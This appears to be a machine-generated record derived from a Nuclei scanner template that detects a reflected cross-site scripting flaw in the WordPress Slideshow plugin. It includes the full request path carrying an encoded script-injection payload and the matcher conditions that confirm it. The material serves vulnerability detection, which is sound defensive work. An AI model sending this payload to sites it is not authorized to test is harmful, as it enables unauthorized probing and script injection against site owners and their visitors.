# Slot: 80fecd7fc3e6c4ac
## Domain
security/nuclei/high

## Invariant
WordPress Slideshow - Cross-Site Scripting

## Context
tags: wordpress, xss, wp-plugin, edb, vuln
cwe: CWE-79
provenance: nuclei-templates/http/vulnerabilities/wordpress/wp-slideshow-xss.yaml

## Actions
- mimic:http_request method=GET paths=[]
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-content/plugins/slideshow-jquery-image-gallery/views/SlideshowPlugin/slideshow.php?randomId=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=['Slideshow', 'Stable tag:'] cond=and
- word part=body values=['</script><script>alert(document.domain)</script>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
/u3+/hsJ6/j0FAIMCRUF/PcVAQMmDgfw9QX89frQ9+P69R0E9f/zFAv/7fkA9QP++QgT9wQSBvsbDfcP/wjPJQIY/Pr5Awf9DRv9CwL29vcG/fbuEPoHBCEF9uQS+fP8E+7+dPIMG/QK+u71/BUJ6RTk/eLxAwgAAvYOBfcNARILCf79EQj3+g0AG+4BA/v59RjvBv/4+g319/AXDgn6/wf7/h4O2gYL/Pjw/fjj8/sFFAwK/e3yHfj2+vsTH/rl6QoVDf4AA+waCPgF9QYL7gb46AcQ8+3x8xoSDOkN8oHm9Qzr6fvyBh0gC/jX/vsS6gAJ8usL5wT6Jx4Y8AMYDeUBDQP+Bv3u/QPbDvns+ggGE/MCFwwP8/3x/gb08+wT+v7pJALyJBEJAhP36+4N+w8U/goU9foWCPP14fAJ+ZkEDRLwAxTX8f/4CvwDChQCBP8H9fk2IwL4/wkK9+r+BwP4Fv/5DgDzCeoA+ecXEBT7CAoA/g8NCfH/BgXv/Qj1

## Metadata
- source: marked
- severity: high
